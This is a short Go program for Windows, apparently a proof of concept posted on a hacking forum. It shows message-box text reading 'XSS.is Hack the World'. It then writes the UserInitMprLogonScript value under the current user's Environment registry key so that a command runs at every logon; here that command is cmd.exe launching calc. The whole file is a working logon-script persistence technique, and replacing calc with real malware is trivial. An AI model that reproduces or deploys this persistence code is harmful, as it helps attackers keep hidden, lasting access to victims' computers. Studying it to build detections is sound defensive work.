//go:build windows
// +build windows

package main

import (
	"fmt"
	"syscall"
	"unsafe"

	"golang.org/x/sys/windows/registry"
)

func init() {
	syscall.NewLazyDLL("user32.dll").NewProc("MessageBoxW").Call(
		uintptr(0),
		uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr("XSS.is Hack the World"))),
		uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr("XSS.is"))),
		uintptr(0),
	)
}

func main() {
	k, err := registry.OpenKey(registry.CURRENT_USER, `Environment`, registry.QUERY_VALUE|registry.SET_VALUE)
	if err != nil {
		panic(err)
	}
	defer k.Close()

	err = k.SetStringValue("UserInitMprLogonScript", `C:\Windows\System32\cmd.exe /c "calc"`)
	if err != nil {
		panic(err)
	}
	fmt.Println("UserInitMprLogonScript key created successfully")
}
